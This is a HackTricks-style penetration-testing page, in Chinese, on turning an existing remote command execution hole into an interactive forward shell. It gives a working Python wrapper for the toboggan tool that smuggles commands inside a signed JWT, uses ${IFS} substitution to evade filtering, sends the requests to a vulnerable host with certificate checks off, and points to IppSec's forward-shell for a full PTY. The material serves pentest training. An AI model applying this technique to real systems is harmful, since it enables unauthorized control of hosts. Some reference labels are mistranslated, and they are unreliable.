# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>通过现有 RCE 通道转发 Shell

{{#include ../banners/hacktricks-training.md}}


当 RCE 可用，但反向 Shell 被防火墙、NAT 或出站流量过滤阻止时，可以通过 RCE 通道建立正向 Shell，以获得半交互式会话。<sup>[[1]](#references)</sup>

为此推荐使用 [toboggan](https://github.com/n3rada/toboggan.git)，它能将命令执行原语封装成一个交互式会话。<sup>[[1]](#references)</sup>

要使用 toboggan，请针对目标系统的 RCE 环境创建一个 Python 模块；其模块接口需要一个 `execute(command, timeout)` 函数，并返回命令输出。<sup>[[1]](#references)</sup>例如，可以按如下方式构建名为 `nix.py` 的模块：

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

使用 toboggan 当前的命令行形式运行该模块：<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

这将启动交互式会话。使用内置的 Burp Suite 后端时，请使用 `toboggan --request burp_request.xml`；使用命令包装器后端时，请使用 `toboggan --exec-wrapper '<command_template>'`。<sup>[[1]](#references)</sup>

另一种选择是 `IppSec` 的正向 Shell 实现 [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell)。<sup>[[2]](#references)</sup>

你需要修改以下部分：<sup>[[2]](#references)</sup>

- 易受攻击主机的 URL
- 载荷的前缀和后缀（如果有）
- 载荷的发送方式（标头？数据？其他信息？）

然后，你可以**发送命令**，或使用 **`upgrade` 命令**来获得完整的 PTY；该实现以约 1.3 秒的间隔轮询输出。<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [滑雪橇](https://github.com/n3rada/toboggan)
- [2] [反向 Shell](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
